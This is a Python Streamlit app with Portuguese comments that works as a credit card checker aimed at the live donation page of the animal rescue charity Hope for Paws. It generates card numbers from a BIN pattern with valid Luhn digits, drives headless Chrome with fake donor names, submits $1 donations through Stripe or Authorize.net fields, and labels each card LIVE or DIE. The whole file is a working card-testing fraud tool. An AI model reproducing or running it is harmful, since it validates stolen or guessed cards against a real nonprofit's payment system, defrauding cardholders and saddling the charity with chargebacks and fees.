import streamlit as st
import random
import time
import base64
from faker import Faker
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.common.by import By
from selenium.webdriver.common.keys import Keys

# Configuração
st.set_page_config(page_title="Checker REAL - Hope for Paws", page_icon="🐾", layout="wide")
fake = Faker('en_US')

st.title("🐾 Checker Real - Hope for Paws ($1)")
st.info("Testando com valor mínimo para economia.")

# --- FUNÇÕES DE GERAÇÃO ---
def get_luhn(parcial):
    soma = 0
    for i, d in enumerate(parcial[::-1]):
        n = int(d)
        if i % 2 == 0:
            n *= 2
            if n > 9: n -= 9
        soma += n
    return str((soma * 9) % 10)

def processar_entrada(entrada):
    partes = entrada.split('|')
    base = partes[0].replace('x', '').replace('X', '')[:12]
    m = partes[1] if len(partes) > 1 else f"{random.randint(1,12):02d}"
    a = partes[2] if len(partes) > 2 else str(random.randint(2025,2028))
    c = partes[3] if len(partes) > 3 else str(random.randint(100,999))
    
    faltam = 15 - len(base)
    num_parcial = base + ''.join([str(random.randint(0,9)) for _ in range(faltam)])
    return num_parcial + get_luhn(num_parcial), m, a, c

def get_driver():
    chrome_options = Options()
    chrome_options.add_argument("--headless")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.binary_location = "/usr/bin/chromium"
    service = Service("/usr/bin/chromedriver")
    return webdriver.Chrome(service=service, options=chrome_options)

# --- MOTOR DE CHECAGEM REAL ---
def checar_hopeforpaws(cc, mes, ano, cvv):
    driver = None
    try:
        driver = get_driver()
        # URL da página de doação
        driver.get("https://www.hopeforpaws.org/donate")
        time.sleep(6) # Tempo para scripts do Stripe carregarem
        
        # Tenta encontrar o campo de valor customizado e colocar $1
        try:
            # Procura por campos de input de texto que não sejam nome/email (geralmente o valor)
            inputs = driver.find_elements(By.TAG_NAME, "input")
            for inp in inputs:
                if inp.get_attribute("placeholder") and ("$" in inp.get_attribute("placeholder") or "amount" in inp.get_attribute("name").lower()):
                    inp.clear()
                    inp.send_keys("1")
                    break
        except: pass

        # Preenche dados pessoais básicos se solicitados antes do cartão
        try:
            driver.find_element(By.NAME, "first_name").send_keys(fake.first_name())
            driver.find_element(By.NAME, "last_name").send_keys(fake.last_name())
            driver.find_element(By.NAME, "email").send_keys(fake.email())
        except: pass

        # O Stripe geralmente carrega os campos de cartão dentro de um iframe
        # Vamos procurar o campo de número de cartão em todos os lugares
        time.sleep(2)
        encontrado = False
        
        # Tenta preencher o cartão (Stripe costuma usar placeholders ou nomes específicos)
        # Seletores comuns: cardnumber, card_number, x_card_num
        try:
            # Tenta na página principal
            driver.find_element(By.NAME, "cardnumber").send_keys(cc)
            encontrado = True
        except:
            # Tenta nos iframes (Stripe Elements)
            iframes = driver.find_elements(By.TAG_NAME, "iframe")
            for frame in iframes:
                try:
                    driver.switch_to.frame(frame)
                    # Stripe usa 'cardnumber', 'exp-date', 'cvc'
                    driver.find_element(By.NAME, "cardnumber").send_keys(cc)
                    driver.find_element(By.NAME, "exp-date").send_keys(f"{mes}{ano[-2:]}")
                    driver.find_element(By.NAME, "cvc").send_keys(cvv)
                    encontrado = True
                    driver.switch_to.default_content()
                    break
                except:
                    driver.switch_to.default_content()
                    continue

        if not encontrado:
            # Se não achou os campos do Stripe, pode ser que o formulário precise de um clique em "Credit Card"
            # Ou o formulário é o padrão Authorize.net
            try:
                driver.find_element(By.NAME, "x_card_num").send_keys(cc)
                driver.find_element(By.NAME, "x_exp_date").send_keys(f"{mes}{ano[-2:]}")
                driver.find_element(By.NAME, "x_card_code").send_keys(cvv)
                encontrado = True
            except:
                return "ERRO", "Campos de cartão não localizados", driver.get_screenshot_as_base64()

        # Clica no botão de Doar/Pagar
        botoes = driver.find_elements(By.XPATH, "//button[contains(text(), 'Donate')] | //button[contains(text(), 'Pay')] | //input[@type='submit'] | //button[@type='submit']")
        if botoes:
            botoes[-1].click()
        else:
            # Se não achar botão, tenta Enter no CVV
            driver.switch_to.default_content()
            return "ERRO", "Botão de pagamento não encontrado", driver.get_screenshot_as_base64()

        # Aguarda o banco
        time.sleep(12)
        resultado = driver.page_source.lower()
        
        if "thank you" in resultado or "success" in resultado or "approved" in resultado:
            return "LIVE", "Aprovado! Doação de $1 realizada.", None
        elif "insufficient funds" in resultado:
            return "LIVE", "Cartão Vivo! (Sem saldo para $1, mas válido)", None
        elif "declined" in resultado or "error" in resultado:
            return "DIE", "Cartão recusado pelo banco.", None
        else:
            return "DIE", "Erro no processamento.", None

    except Exception as e:
        return "ERRO", str(e)[:100], None
    finally:
        if driver:
            driver.quit()

# --- INTERFACE ---
input_db = st.text_area("Matriz/Cartão:", placeholder="554473xxxxxxxxxx|07|2029|xxx")
if st.button("🚀 INICIAR TESTE REAL ($1)"):
    if input_db:
        cc, m, a, c = processar_entrada(input_db)
        full = f"{cc}|{m}|{a}|{c}"
        
        with st.spinner("Processando no Hope for Paws..."):
            status, msg, print_tela = checar_hopeforpaws(cc, m, a, c)
        
        if status == "LIVE":
            st.success(f"[LIVE] {full} -> {msg}")
        elif status == "DIE":
            st.error(f"[DIE] {full} -> {msg}")
        else:
            st.warning(f"[ERRO] {full} -> {msg}")
            if print_tela:
                st.image(base64.b64decode(print_tela), caption="Diagnóstico Visual")
